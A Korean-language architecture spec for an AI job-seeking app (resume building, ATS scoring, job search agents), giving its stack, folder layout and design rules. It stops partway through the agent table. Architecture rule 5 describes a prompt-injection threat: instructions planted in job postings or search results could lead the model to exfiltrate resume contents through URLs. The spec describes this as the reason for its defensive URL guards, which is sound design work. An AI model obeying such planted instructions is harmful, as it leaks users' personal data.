# PROJECT.md: My Offer Agent

> 이 파일은 AI 코딩 도구(Cursor, Claude Code)가 참조하는 **아키텍처 규칙·스펙의 정본**입니다.
> 모든 코드 생성 시 이 문서의 스펙을 따르세요. 코드와 다르면 코드가 옳고, 그 즉시 이 문서를 고칩니다.
>
> 자매 문서: 세션 운영 규칙·비용·환경 함정은 `CLAUDE.md`, 시스템 전체 기술 문서는
> `TECHNICAL.md`(영어), 검증 하네스 사용법은 `scripts/verify/README.md`.

## 서비스 개요

- **이름**: My Offer Agent
- **도메인**: MyOfferAgent.com
- **한줄 소개**: AI 에이전트가 이력서 작성부터 ATS 분석, 맞춤 채용공고 탐색, 지원 전략까지 취업 준비 전 과정을 함께하는 커리어 파트너
- **대상 사용자**: 미국 취업을 준비하는 대학생/주니어 개발자

## 기술 스택 (2026년 7월 기준)

| 항목 | 기술 | 버전 |
|------|------|------|
| 프레임워크 | Next.js (App Router) | 16.2.x |
| 에이전트 | @openai/agents (TypeScript) | 0.6.x |
| LLM | `MODEL_CONFIG`: 환경변수로 재정의 가능 (기본: gpt-5.5 / gpt-5.4-mini). 방문자 키는 claude-opus-5-5 · gemini-4-hydrogen 도 (버튼 작업만) | - |
| Anthropic SDK | @anthropic-ai/sdk (방문자 Anthropic 키 전용, `lib/agents/anthropic-client.ts`) | 1.14.x |
| 스타일링 | Tailwind CSS | v4 |
| 검증 | Zod | v4 |
| 마크다운 | react-markdown | - |
| PDF 파싱 | pdfjs-dist (**로컬 번들** 동적 import) | 5.5.x |
| DOCX 생성 | docx (클라이언트, 동적 import) | 9.7.x |
| LaTeX 이력서 | Jake's Resume `.tex` 생성(순수 함수, 의존성 없음) + 같은 모양 HTML(Latin Modern OTF, `public/fonts/lm/`) | - |
| 아이콘 | lucide-react | - |
| 테스트 | vitest (순수 로직 + 도구 · 파이프라인 실행 경로 733개, 파일 46) + 검증 하네스 7종 (`scripts/verify/`, 다섯은 모델 호출 없음) | 3.2.x |
| 서버 보호 | server-only (`lib/agents/tools/*`, `lib/agents/pipelines/*`, openai-client, anthropic-client, runner, rate-limit, access) | - |
| 배포 | Cloudflare Workers (@opennextjs/cloudflare + wrangler, push 시 Workers Builds 자동 배포) | - |

## 프레임워크 주의사항

### Next.js 16

- Turbopack이 기본 번들러지만, 이 프로젝트는 `dev`와 `build` **모두** `--webpack`을 강제합니다.
  Turbopack 산출물은 OpenNext 청크 번들링과 비호환입니다 (자세한 증상은 아래 배포 절).
- React Compiler 활성화 (`next.config.ts`의 `reactCompiler: true` + `babel-plugin-react-compiler`)
- `serverExternalPackages`는 제거됨: pdfjs를 클라이언트에서만 동적 import하므로 불필요하고,
  워커 파일 번들링과 충돌합니다.
- `headers()`로 CSP 등 보안 헤더를 전 경로에 적용합니다.
- `next build`에서 linter 자동 실행 안 함

### Tailwind v4

- `tailwind.config.ts` **없음**. CSS-first 설정만 사용.
- 테마 설정은 CSS 파일에서 `@import "tailwindcss"` + `@theme { }` 디렉티브
- `bg-gradient-to-*` → `bg-linear-to-*` (v4 정식 이름)
- PostCSS: `postcss.config.mjs`에서 `@tailwindcss/postcss` 플러그인 사용

### ⚠️ 지시문 작성 시 흔한 실수

`definitions.ts`의 지시문은 **템플릿 리터럴**입니다. 마크다운 습관대로
백틱으로 코드를 감싸면 문자열이 거기서 끝나 **빌드가 깨집니다**:

```ts
() => `... Set `sponsorship` on each job ...`   // ✗ 문자열이 조기 종료됨
() => `... Set the sponsorship field ...`       // ✓
```

도구 이름·필드 이름은 그냥 평문으로 쓰세요. 모델은 백틱이 없어도 알아봅니다.
(`npm run check`의 빌드 단계가 잡아 주지만, 알고 있으면 한 번 덜 겪습니다.)

### @openai/agents SDK (TypeScript)

- 공식 문서: https://openai.github.io/openai-agents-js/
- Zod v4 필수 의존성
- 핵심 API:
  ```typescript
  import { Agent, run, handoff, webSearchTool } from '@openai/agents';
  import { z } from 'zod';
  ```
- **`new Agent<AppContext>({...})` 사용**: `Agent.create()`가 아닙니다.
  `Agent.create()`는 반환 타입의 컨텍스트를 `UnknownContext`로 고정해 버려서
  타입이 지정된 실행 컨텍스트를 쓸 수 없습니다. `Agent.create()`의 이점(핸드오프
  체인에서 `outputType` 유니온 추론)은 모든 에이전트가 텍스트 출력인 이 프로젝트에
  해당되지 않습니다.
- **실행 컨텍스트**: `run(agent, input, { context })` → 도구는 `execute(input, runContext)`의
  두 번째 인자로 받고, `runContext.context`가 우리 객체입니다 (`lib/agents/context.ts`).
  이력서 정본이 여기 있으며, **모델에게 전송되지 않습니다.**
- **동적 지시문**: `instructions`는 함수를 받습니다:
  `(runContext, agent) => string`. 로케일·이력서 상태에 따라 지시문을 생성합니다.
- **스트리밍**: `run(agent, input, { stream: true })` → `StreamedRunResult`.
  `for await (const e of streamed)`로 순회하며 이벤트 타입은 3종:
  - `agent_updated_stream_event`: 핸드오프 실시간 감지 (`e.agent.name`)
  - `run_item_stream_event`: `e.name`이 `tool_called` / `tool_output` 등
  - `raw_model_stream_event`: `e.data.type === 'output_text_delta'`면 `e.data.delta`가 텍스트 조각
  순회 후 `await streamed.completed`, 그리고 `streamed.currentAgent` / `streamed.lastResponseId` 사용.
- **대화 체인**: `streamed.lastResponseId` → 다음 턴에서 `previousResponseId`로 전달
- hosted tool: `webSearchTool()` (import 후 배열에 추가)
- function tool: `tool()` 헬퍼 + Zod 스키마. 도구 파라미터는 `.optional()` 대신
  `.default()`를 쓰세요 (strict JSON Schema 변환 때문).

## 폴더 구조

```
~/Desktop/main/dev/myofferagent-com/
├── src/
│   ├── app/
│   │   ├── layout.tsx              ← 루트 레이아웃 (다국어/테마 Provider, 서버 HTML 은 늘 lang="en")
│   │   ├── page.tsx                ← 랜딩 페이지 (스크롤형, 테마와 상관없이 다크 · components/landing 조립)
│   │   ├── globals.css             ← Tailwind v4 테마 + CSS 변수
│   │   ├── error.tsx               ← 전역 에러 바운더리
│   │   ├── global-error.tsx        ← 루트 레이아웃 밖 오류의 최후 방어선
│   │   ├── not-found.tsx           ← 404 페이지
│   │   ├── robots.ts / sitemap.ts  ← 크롤러 정책 (현재 noindex) + 공개 경로 4개 (영어 · /ko 짝, hreflang)
│   │   ├── favicon.ico · apple-icon.png · opengraph-image.png ← 브랜드 마크 (components/ui/BrandMark 와 같은 그림)
│   │   ├── agent/
│   │   │   ├── page.tsx            ← 작업 공간 화면 (components/workspace/Workspace)
│   │   │   ├── loading.tsx         ← 로딩 스켈레톤
│   │   │   └── error.tsx           ← 작업 공간 에러 바운더리
│   │   ├── ko/                     ← 한국어 주소 (/ko · /ko/agent): 영어 페이지를 다시 내보내고 메타데이터만 한국어. [...rest] 는 404 를 서버에서 한국어로
│   │   └── api/
│   │       └── agent/
│   │           ├── route.ts        ← [백엔드] 에이전트 API (POST: 채팅 · 안내형 작업 SSE · GET: AI 사용 상태)
│   │           └── route.test.ts   ← 닫힌 접근에서 작업도 503 등 관문 순서 고정
│   ├── lib/
│   │   ├── types.ts                ← API 요청/응답 + TaskRequest · 공고 · 선택지 · 카드 타입 + SSE 이벤트 유니온 (프론트·백 공유)
│   │   ├── agent-client.ts         ← SSE 클라이언트 (fetch + 수동 파싱; EventSource는 POST 불가)
│   │   ├── rate-limit.ts           ← ⚠️ server-only: Cloudflare 레이트리미터 바인딩 + 폴백
│   │   ├── access.ts               ← ⚠️ server-only: AI 사용 판정 (방문자 키 BYOK, 승인에 provider · AGENT_ACCESS closed 기본 · invite · open)
│   │   ├── key-shape.ts            ← 방문자 키 앞머리로 공급자 정하기 (sk-ant- Anthropic · AIza Google · 그 밖의 sk- OpenAI), KEY_TASKS_ONLY. 서버 · 화면 공용 순수 모듈
│   │   ├── redact.ts               ← 로그 · 오류 문구에서 키 모양(sk- · sk-ant- · AIza · Bearer) 가리기
│   │   ├── ai-label.ts             ← AI 표시: data-ai-generated · IPTC digitalSourceType (생성 · 혼합 두 종류)
│   │   ├── usage-format.ts         ← 응답별 사용량 한 줄 (말풍선 아래, 화면 전용)
│   │   ├── read-body.ts            ← JSON 형식 확인 · 바이트를 세며 본문 읽기(상한에서 끊음)
│   │   ├── i18n.ts                 ← 다국어 번역 키 (ko/en)
│   │   ├── i18n-context.tsx        ← 다국어 Context (언어는 주소에서: usePathname → localeFromPath, 링크는 href())
│   │   ├── locale-path.ts          ← 주소와 언어 (영어 기본 · 한국어는 /ko 접두사)
│   │   ├── theme-context.tsx       ← 다크/라이트 테마 Context
│   │   ├── prefs-store.ts          ← 테마 외부 저장소 + 페인트 전 인라인 스크립트 (테마 · lang)
│   │   ├── use-modal-overlay.ts    ← 모바일 모달 훅 (포커스 트랩·Escape·포커스 복귀)
│   │   ├── url-utils.ts            ← isSafeUrl() 공유 유틸 (XSS 방지)
│   │   ├── tasks/                  ← 안내형 작업 요청 (순수 모듈, server-only 없음)
│   │   │   ├── parse.ts            ← parseTask: body.task 검증. 문자열은 거절하지 않고 TASK_LIMITS 까지 자름
│   │   │   ├── compose.ts          ← 공고 검색 조건 → Job Scout 에 줄 사용자 메시지 한 줄
│   │   │   └── errors.ts           ← TaskError · taskErrorCode (화면도 읽음)
│   │   ├── postings/               ← 공고 읽기 (순수 모듈, fetch · now 를 인자로 받음)
│   │   │   ├── index.ts            ← 바깥에 내보내는 것 모음
│   │   │   ├── resolve.ts          ← resolvePosting: 붙여넣은 본문 → 공급자 API → JSON-LD → 본문 순서
│   │   │   ├── url-guard.ts        ← 주소 검사 (https · 기본 포트 · IP 리터럴 · 예약 이름 · 자기 도메인 · 읽지 않는 호스트)
│   │   │   ├── fetch-page.ts       ← fetchGuarded: 리다이렉트를 손으로 따라가며 홉마다 재검사, 시간 · 크기 상한
│   │   │   ├── providers.ts        ← Greenhouse · Lever · Ashby 공개 API
│   │   │   ├── jsonld.ts           ← JobPosting JSON-LD 찾기
│   │   │   ├── html-text.ts        ← HTML → 평문
│   │   │   ├── freshness.ts        ← 신선도 계산 (fresh · aging · stale · expired · unknown)
│   │   │   ├── verify-links.ts     ← report_jobs 카드 전 링크 확인 (공급자 API 로만 · 닫힌 공고 빼기 · linkStatus)
│   │   │   ├── user-urls.ts        ← 사용자가 대화에 적은 주소인가 (fetch_posting 은 이 주소만 읽음)
│   │   │   └── errors.ts           ← PostingError (작업 오류 코드를 실음)
│   │   ├── session/                ← 작업 공간의 세션 (화면 쪽)
│   │   │   ├── use-agent-session.ts ← 스트림 · 상태 훅 (sendChat · runTask · submitComposer · retry · stop, 옛 ChatInterface 로직, tasksOnly · blockedByKey · retryLocked)
│   │   │   ├── key-access.ts       ← 보내질 키로 무엇을 잠글지 (keyAccess · needsAgentLoop · keyLabel)
│   │   │   ├── job-action.ts       ← 공고 카드 단추가 할 일 (jobCardAction: 서버가 확인한 링크 live 만 바로 보내고 나머지는 양식) + 테스트
│   │   │   ├── digest.ts           ← 보내는 기록에 카드 요약([Shown to the user as cards]) · 작업 한 줄([Action]) 붙이기
│   │   │   ├── next-steps.ts       ← 다음 행동 칩 순수 규칙 · 진행 단계 값 · postingInputFrom
│   │   │   ├── task-meta.ts        ← 작업의 화면용 이름 · 요약 · 진행 문구 · 오류 문구
│   │   │   ├── resume-edits.ts     ← 카드에서 고른 문장을 이력서에 반영 (locate.ts + provenance)
│   │   │   └── types.ts            ← TimelineMessage (React 없는 파일)
│   │   ├── resume/                 ← ★ 이력서 도메인 (정본 · 렌더링 · 채점)
│   │   │   ├── schema.ts           ← Zod ResumeDocument 정본 + merge/upsert/completeness
│   │   │   ├── ats.ts              ← 규칙 기반 채점 65점 (LLM은 키워드·문법 35점만, 문구는 ko · en)
│   │   │   ├── locate.ts           ← 불릿 찾기 · 바꾸기 · 더하기 (서버 · 화면 공용 순수 모듈)
│   │   │   ├── store.ts            ← useSyncExternalStore 외부 저장소 + localStorage
│   │   │   ├── use-resume.ts       ← 이력서 훅 (store의 얇은 래퍼 + 에이전트가 쓴 칸)
│   │   │   ├── provenance.ts       ← 에이전트가 쓴 칸 찾기 (base · 서버 · 병합 비교, 순수 함수)
│   │   │   ├── provenance-store.ts ← 그 칸 경로의 localStorage 저장소 (moa.resume.ai.v1)
│   │   │   ├── ai-metadata.ts      ← 내보내기 AI 메타데이터 (JSON · MD · DOCX, 브라우저 인쇄 PDF 는 못 넣음)
│   │   │   ├── export.ts           ← PDF(Jake 판 HTML 을 iframe 인쇄)/DOCX/MD/JSON/.tex · Overleaf 열기: 클라이언트 전용
│   │   │   └── render/
│   │   │       ├── shared.ts       ← 섹션 순서·날짜·연락처 공용 규칙
│   │   │       ├── markdown.ts     ← doc → 마크다운 / 평문 (순수 함수, LLM 없음)
│   │   │       ├── latex.ts        ← doc → Jake's Resume .tex (pdflatex · xelatex 갈래, 모든 값 escapeLatex)
│   │   │       ├── overleaf.ts     ← Overleaf 새 프로젝트로 폼 POST (사용자 클릭에서만)
│   │   │       ├── jake-model.ts   ← doc → 줄 · 간격 모델 (화면 미리보기 · 인쇄 공용)
│   │   │       ├── jake-css.ts     ← 종이 치수 · 글꼴 (LaTeX 컴파일 결과에서 잰 값, JAKE_PAGE)
│   │   │       ├── jake-tree.ts    ← 모델 → 요소 나무 (React 종이와 인쇄 문서가 같이 씀)
│   │   │       ├── print-jake.ts   ← doc → Jake 판 인쇄용 HTML (브라우저 "PDF 로 저장" 의 원본)
│   │   │       └── docx.ts         ← doc → .docx Blob (동적 import)
│   │   └── agents/
│   │       ├── constants.ts        ← ⚠️ AGENT_NAMES 상수 (client-safe)
│   │       ├── intent.ts           ← 의도 감지 순수 함수 (테스트 가능; 에이전트 그래프 미참조)
│   │       ├── routing.ts          ← 의도 → 시작 에이전트 결정 (채팅 경로에만)
│   │       ├── context.ts          ← AppContext (이력서 정본 + locale + emitted + toolUsage) · collectStructured
│   │       ├── usage.ts            ← 실행 한 번의 사용량 합계 · 서버 로그 한 줄 ([usage], task=)
│   │       ├── definitions.ts      ← 6개 에이전트 (bottom-up, 동적 instructions)
│   │       ├── openai-client.ts    ← ⚠️ server-only: 도구 · 파이프라인의 원시 호출 (callJson · callText · callTextStream). 재시도·타임아웃·파라미터 자가복구. Anthropic 설정이면 맨 앞에서 anthropic-client 로 넘김
│   │       ├── anthropic-client.ts ← ⚠️ server-only: 방문자 Anthropic 키의 호출 (공식 SDK, 모든 호출을 스트림으로 받음, effort · 서버 쪽 폴백 · stop_reason 검사)
│   │       ├── anthropic-wire.testutil.ts ← 테스트 전용: 메시지 하나를 Anthropic SSE 로 풀기
│   │       ├── json-extract.ts     ← 모델 응답에서 JSON 객체 읽기 (원문 먼저, 안 되면 가장 바깥 { })
│   │       ├── llm-config.ts       ← 모델 공급자 설정 (운영자 openai 기본 · meta, 방문자 키는 openai · anthropic · google). 요청마다 env 읽음, agentLoop
│   │       ├── provider-errors.ts  ← 방문자 키 오류 분류 (KEY_REJECTED · KEY_QUOTA · KEY_NO_MODEL, 세 회사의 오류 모양)
│   │       ├── runner.ts           ← ⚠️ server-only: 공급자에 묶인 Agents SDK Runner (설정마다 하나)
│   │       ├── sanitize.ts         ← 울타리(fence)·마커 접기·inlineValue (인젝션 방어)
│   │       ├── fabrication.ts      ← 날조 수치 검출 (improve_bullets·report_match·파이프라인 공용, unsupportedNumbers)
│   │       ├── model-config.ts     ← MODEL_CONFIG (llm-config 를 읽는 getter)
│   │       ├── index.ts            ← re-export + getAgentByName
│   │       ├── pipelines/          ← ⚠️ server-only: 직행 작업 (에이전트 루프 없이 모델 호출 1~2번)
│   │       │   ├── run-task.ts     ← runTask 분배기 (단계마다 tool_start · tool_end)
│   │       │   ├── import-resume.ts ← 원문 → 정본 (import_resume_text 도구와 공용)
│   │       │   ├── ats.ts          ← analyzeResume (analyze_ats 도구와 공용, 공고 기준 키워드)
│   │       │   ├── match.ts        ← matchPosting · finalizeMatch (report_match 와 공용)
│   │       │   ├── cover-letter.ts ← 스트리밍 커버레터 (warnings)
│   │       │   └── bullets.ts      ← 불릿 대안 둘 · 메모에서 초안
│   │       └── tools/
│   │           ├── resume-tools.ts   ← ⚠️ server-only: 이력서 부분 패치 도구 8개
│   │           ├── analysis-tools.ts ← ⚠️ server-only: import/ATS/fetch_posting/jobs/match 리포트
│   │           └── interaction-tools.ts ← ⚠️ server-only: offer_choices (입력창 위 보기 버튼)
│   └── components/
│       ├── pdf-loader.ts           ← pdfjs-dist 동적 로드
│       ├── landing/                ← 랜딩 섹션들 + ResumeMorph(히어로 카드) · AmbientVideo · AppLink(손이 닿을 때 미리 받기) · hooks(useInView · useCenterIndex · usePauseOffscreen) · media.ts
│       ├── workspace/              ← ★ /agent 작업 공간 (예전 ChatInterface 를 대체)
│       │   ├── Workspace.tsx       ← 배치 (레일 · 가운데 · 캔버스, 폰은 위 막대 · 서랍 · 전체 화면 캔버스)
│       │   ├── JourneyRail.tsx     ← 진행 단계 레일 4단계 (값은 실제 데이터에서)
│       │   ├── Launcher.tsx        ← 기록이 비었을 때의 할 일 화면
│       │   ├── StageActions.tsx    ← 단계마다의 행동 버튼 (런처 · 레일 공용)
│       │   ├── Timeline.tsx        ← 진행 목록 (말풍선 · 작업 알약 · 카드)
│       │   ├── Composer.tsx        ← 입력창 + 작업 메뉴 + PDF 첨부 + AI 고지
│       │   ├── ChoiceBar.tsx       ← 에이전트가 낸 보기 (offer_choices)
│       │   ├── NextSteps.tsx       ← 다음 행동 칩
│       │   ├── Canvas.tsx          ← 이력서 캔버스 (머리 · [미리보기] [편집] 탭 · 내보내기 줄, 데스크톱 열 · 폰 대화 상자)
│       │   ├── context.tsx         ← WorkspaceProvider (카드 · 레일이 같은 행동을 부름)
│       │   ├── ui.ts               ← 공용 클래스 묶음 (글자 12px 이상, 11px 는 대문자 라벨만)
│       │   ├── cards/              ← ATSScoreCard · JobCard · MatchCard · PostingCard · BulletSuggestionsCard · CoverLetterCard · StructuredBlock · parts
│       │   ├── forms/              ← FormShell · ImportSheet · PostingForm · SearchForm
│       │   ├── canvas/             ← PreviewPane(종이 · 한 장 계측 · 밀도 고르기 · 폭 경고) · PaperZoom(크게 보기) · ExportBar(PDF · LaTeX · 다른 형식) · Segmented · density
│       │   └── paper/              ← ResumePaper(Jake 종이) · PaperFrame(축소 · 쪽 경계 · 밀도 auto) · use-page-fit(쪽 수 · 채움 · 폭을 넘는 줄) + 테스트
│       ├── chat/
│       │   ├── AccessNotice.tsx     ← AI 비공개 · 초대 안내와 초대 코드 · 방문자 키 입력 (칸 하나, 붙여 넣으면 읽힌 회사와 되는 일)
│       │   └── MessageBubble.tsx    ← react-markdown 렌더링 + 스트리밍 커서 + AI 생성 표시 · 사용량
│       ├── resume/
│       │   ├── ResumePanel.tsx      ← ★ 실시간 이력서 편집 패널 (캔버스 안쪽)
│       │   └── EditableText.tsx     ← 인라인 편집 입력 (항상 input, 모드 전환 없음)
│       └── ui/
│           ├── Toast.tsx            ← 토스트 알림
│           ├── AiBadge.tsx          ← "AI 생성" · "AI 활용" · "AI" 표시
│           └── BrandMark.tsx        ← 브랜드 마크 (인라인 SVG, 파비콘과 같은 그림)
├── public/media/                   ← 랜딩 영상 · 그림 (출처와 인코딩은 scripts/media/README.md)
├── public/fonts/lm/                ← Latin Modern OTF 8개 (종이 미리보기 · 인쇄, tectonic 번들과 같은 파일) + 라이선스 원문 · README(해시)
├── .env.local                      ← OPENAI_API_KEY (+ 로컬 검증용 AGENT_ACCESS=open)
├── next.config.ts
├── tsconfig.json
├── eslint.config.mjs
├── postcss.config.mjs
├── scripts/verify/                 ← 실브라우저·workerd 검증 하네스 (자체 README 참고): browser · a11y · checkmarks · e2e
│                                      와 과금 없는 flows(모의 SSE 화면 흐름) · canvas(캔버스) · probe-task(가짜 키 서버 점검)
├── scripts/media/README.md         ← 랜딩 미디어 출처 · 프롬프트 · ffmpeg 명령
├── wrangler.toml                   ← Cloudflare Workers 배포 설정 (레이트리미터 바인딩 포함)
├── open-next.config.ts             ← OpenNext 어댑터 설정
├── LICENSE                         ← MIT 라이선스
└── PROJECT.md                      ← 이 파일
```

## ⚠️ 아키텍처 핵심 규칙 (반드시 준수)

### 1. server-only 순환 참조 방지

- `lib/agents/tools/*`, `lib/agents/pipelines/*`, `openai-client.ts`, `anthropic-client.ts`, `runner.ts`, `lib/rate-limit.ts`, `lib/access.ts` 첫 줄에 `import 'server-only'`
  (`lib/tasks/*` · `lib/postings/*` · `lib/resume/locate.ts` · `lib/key-shape.ts` · `lib/session/key-access.ts` 는 화면과 테스트도 읽는 순수 모듈이라 넣지 않음)
- `index.ts`는 이들을 transitively import → **client 컴포넌트에서 import 금지**
- **client 컴포넌트**에서 에이전트 이름이 필요하면 → `@/lib/agents/constants`
- **테스트 가능한 순수 로직**은 별도 파일로 분리 (`intent.ts`가 그 예):
  `server-only`를 끌어오는 모듈에 섞으면 vitest에서 import할 수 없습니다.

### 2. 이력서 상태는 컨텍스트에 산다 (가장 중요)

이력서 정본(`ResumeDocument`)은 **서버 실행 컨텍스트**에 있고, 도구는 **부분 패치**만 합니다.

```
클라이언트(localStorage) --resumeDoc--> route.ts --context--> 도구가 패치
                        <--resumeDoc--            <--ctx.resume
```

- 서버는 무상태 → Cloudflare Workers에 그대로 배포 (DB 불필요)
- 사용자가 편집 패널에서 고친 내용이 다음 턴에 에이전트에게 그대로 전달됨
- **LLM이 이력서 전체를 재직렬화하지 않습니다.** 바뀐 필드만 말하면 코드가 나머지를 보존합니다.

> 과거 설계: Builder가 `generate_resume_markdown({ resumeJson: "<전체 JSON 문자열>" })`을
> 호출해야 했습니다. LLM이 매번 기억에서 이력서 전체를 다시 써야 했고, 한 필드라도
> 빠뜨리면 그대로 유실됐습니다. 파라미터 타입이 `string`이라 Zod 검증도 우회됐습니다.

### 3. 렌더링은 결정론적 코드, LLM은 내용만

- `lib/resume/render/*`는 **순수 함수**입니다. LLM을 호출하지 않습니다.
- LLM은 *내용을 좋게 만드는* 일만 합니다 (`improve_bullets`).
- ATS 채점도 같은 원칙: 셀 수 있는 것(포맷·구조·성과·가독성 65점)은 코드가,
  판단이 필요한 것(키워드·문법 35점)만 LLM이 맡습니다. → 점수가 재현 가능합니다.

### 4. 라우팅은 **첫 턴에만** 개입한다

`lib/agents/routing.ts`는 대화가 시작될 때만 에이전트를 고릅니다.
**대화 도중에는 절대 강제 전환하지 않습니다.** 전환은 전부 handoff가 담당합니다.

이유 1: 정규식 오탐의 대가가 너무 큽니다. 실측:
```
"제 프로젝트는 채용공고 크롤러입니다"  → search 로 오판
"I built a job search platform"        → search 로 오판
```
취업 준비생의 대표적인 포트폴리오가 채용 사이트입니다. 이력서를 쓰던 학생이
자기 프로젝트를 설명하는 순간 Job Scout으로 끌려가고, 돌아올 길이 없었습니다.

이유 2: `previousResponseId`로 이어지는 대화에서 에이전트를 갈아타면
이전 에이전트의 **도구 호출 기록**을 새 에이전트가 읽게 됩니다. 모델이 그 도구를
다시 호출하면 SDK가 `Tool ... not found in agent` → `ModelBehaviorError`로
런 전체를 중단시킵니다 (`runner/modelOutputs.mjs`에서 확인).
SDK의 해법인 `handoff({ inputFilter })`는 로컬 상태만 고칠 수 있어
서버에 저장된 기록에는 손대지 못합니다.

그래서 `definitions.ts` 하단에서 **역방향 handoff 경로**를 모두 열어 둡니다
(Scout→Analyzer/Builder, Match→Scout, Writer→Builder/Scout/Match, Analyzer→Builder).
순환은 문제되지 않습니다: `maxTurns`가 상한을 겁니다.

안내형 작업(`body.task`)은 라우팅을 거치지 않습니다. `job_search` 를 뺀 여섯 가지는 에이전트 루프 없이
`runTask` 로 가고, `job_search` 는 사슬 없이 Job Scout 에서 시작합니다.

### 5. 새 기능은 작업 종류 + 파이프라인으로 넣는다 (2026-11-30)

- 화면에서 시작하는 새 기능은 채팅 지시문에 규칙을 더해 넣지 않습니다. `TaskRequest`(`lib/types.ts`)에 종류를
  더하고 `lib/tasks/parse.ts` 에 검증을, `lib/agents/pipelines/` 에 파이프라인을, `run-task.ts` 에 분배를 둡니다.
  자유 채팅은 의도 오판 · 되묻기 · 핸드오프 왕복으로 경로가 흔들리고 호출이 4~5번 붙지만, 작업은 1~2번입니다.
- 작업 입력의 문자열은 거절하지 않고 `TASK_LIMITS` 까지 자릅니다. 사용자가 고칠 수 있는 실패는 `TaskError`
  코드(`TASK_ERROR_CODES`)로 내고, 메시지에는 코드만 넣습니다(서버가 로그에 남깁니다).
- 파이프라인은 `ctx.llm` 을 인자로 받아 모델을 부르고 환경 키로 가지 않습니다(`callJson` · `callText` ·
  `callTextStream` 은 `llm` 이 없으면 던집니다). 방문자 키 요청이 운영자 키로 과금되는 길을 막습니다.
- 직행 작업은 세 회사 키(OpenAI · Anthropic · Google)에서 다 돌아야 합니다. 모델은 `callJson` · `callText` ·
  `callTextStream` 으로만 부르고 공급자별 SDK 를 파이프라인에서 직접 부르지 않습니다(Anthropic 은 `openai-client.ts`
  가 넘깁니다). 에이전트 루프(Responses API · 호스팅 웹 검색 · `previousResponseId`)를 쓰는 작업은 OpenAI 키에서만
  되므로, 그런 작업 종류를 더하면 route 의 `KEY_TASKS_ONLY` 관문과 `lib/session/key-access.ts` 의 `needsAgentLoop`
  에 함께 넣습니다(지금은 둘 다 채팅과 `job_search` 만 봅니다).
- 외부 주소를 읽는 코드는 `lib/postings/fetch-page.ts` 의 `fetchGuarded` 를 거칩니다(주소 검사를 홉마다 다시 하고
  시간 · 크기 상한을 겁니다). 사용자나 모델이 준 주소를 직접 `fetch` 하지 않습니다.
- 서버가 임의의 호스트로 여는 주소는 사용자가 준 것이어야 합니다. 모델이 고른 주소는 그대로 열지 않습니다
  (`fetch_posting` 은 `ctx.userUrls` 에 있는 주소만, 링크 확인은 공급자 API 주소를 다시 조립). 모델이 읽는 공고 ·
  검색 결과에 심긴 지시가 이력서 내용을 주소에 실어 내보내는 통로가 되기 때문입니다. 새 도구가 주소를 받아
  요청을 보낸다면 `lib/postings/user-urls.ts` 의 검사를 먼저 거칩니다. 화면도 같습니다: 공고 카드의 주소는 모델이
  쓴 것이라 서버가 확인한 링크(`linkStatus: 'live'`)만 곧바로 작업으로 보내고, 나머지는 사용자가 주소를 보고 보내는
  공고 양식으로 엽니다(`lib/session/job-action.ts` 의 `jobCardAction`).
- 모델이 한 번도 답하지 않은 직행 작업에는 서버가 읽어 온 공고를 돌려주지 않습니다(`usage.requests === 0` 이면
  `structured` 에서 `posting` 을 뺌). 방문자 키는 모양만 보고 통과시키므로, 돌려주면 가짜 키로 임의의 공개 페이지를
  대신 읽어 주는 길이 됩니다.
- 출력 한도에 걸린 응답(`finish_reason: length` · Anthropic `max_tokens`)은 본문이 있어도 오류(status 200 · code
  `length`)이고 재시도하지 않습니다. 화면에는 `OUTPUT_LIMIT` 로 갑니다. 작업별 출력 상한(`maxTokens`)은 추론 토큰이
  먼저 쓰는 몫까지 셉니다: 가져오기 16,000 · ATS 6,000 · 매칭 10,000 · 불릿 다듬기 10,000 · 초안 6,000 ·
  커버레터 8,000(에이전트 도구 `improve_bullets` 는 1,500).
- 카드에 싣는 수치는 코드가 다시 계산합니다(충족률 · 신선도 · 점수 합). 모델이 쓴 수치를 그대로 크게 보여 주지
  않고, 이력서 · 공고에 없는 수치는 `fabrication.ts` 로 되돌리거나 경고합니다.

### 6. 화면의 다음 행동은 순수 규칙으로 정한다

다음 행동 칩은 `lib/session/next-steps.ts` 의 순수 함수가 마지막 카드 · 이력서 상태 · 공고 보유만 보고 정합니다.
모델에게 묻지 않습니다. 같은 화면이면 늘 같은 칩이 나와야 사용자가 배웁니다. 에이전트가 `offer_choices` 로
보기를 냈을 때만 그 보기가 칩 자리를 대신합니다.

### 7. 종이 치수는 LaTeX 대조 없이 고치지 않는다

`lib/resume/render/jake-css.ts` · `jake-model.ts` 의 치수 · 간격 · 글꼴과 `components/workspace/paper/` 의 축소
방식은 `toLatex` 결과를 컴파일한 PDF 와 줄 단위로 맞춘 값입니다. 고치면 여러 문서 × 두 밀도로 줄바꿈 · 쪽 수
대조를 다시 합니다(대조 하네스는 세션 임시 폴더에 있었고 저장소에 없습니다). 종이는 늘 실제 폭(8.5in)으로 그리고
축소는 `transform` 으로만 합니다. 폭을 바꾸면 줄바꿈이 달라집니다.

## 에이전트 아키텍처

### 플로우

아래는 채팅 경로입니다. 안내형 작업은 이 그림을 거치지 않습니다(규칙 4 끝 · TECHNICAL.md §2).

```
사용자 → [route.ts 서버사이드 라우팅] → 적절한 에이전트
            │
            ├── 검색 의도 → jobScoutAgent (web_search)
            │                    ↓ (LLM handoff, 사용자가 공고 선택 시)
            │               matchStrategyAgent
            │                    ↓ (LLM handoff)
            │               applicationWriterAgent
            │
            ├── 이력서 있음/분석 → resumeAnalyzerAgent
            │                         ↓ (LLM handoff)
            │                     jobScoutAgent 또는 matchStrategyAgent
            │
            ├── 이력서 없음/작성 → resumeBuilderAgent
            │                         ↓ (LLM handoff)
            │                     resumeAnalyzerAgent
            │
            └── 의도 불분명 → triageAgent (LLM 라우팅)
                               ├── transfer_to_resume_builder
                               ├── transfer_to_resume_analyzer
                               ├── transfer_to_job_scout
                               ├── transfer_to_match_strategy   ← 공고를 직접 붙여넣은 첫 턴
                               └── transfer_to_application_writer ← 커버레터 요청 패러프레이즈
```

### 에이전트별 스펙

모든 에이전트는 `MODEL_CONFIG.standard`를 사용합니다.

| # | 에이전트 | 역할 | 도구 | handoff 대상 |
|---|---------|------|------|-------------|
| 0 | triageAgent | 의도 파악 후 라우팅 | 없음 | builder, analyzer, scout, match, writer |
| 1 | resumeBuilderAgent | 대화형 이력서 작성 | `RESUME_BUILDER_TOOLS` (패치 8개), offer_choices | analyzer |
| 2 | resumeAnalyzerAgent | ATS 100점 분석 | get_resume, import_resume_text, analyze_ats, offer_choices | scout, match, builder |
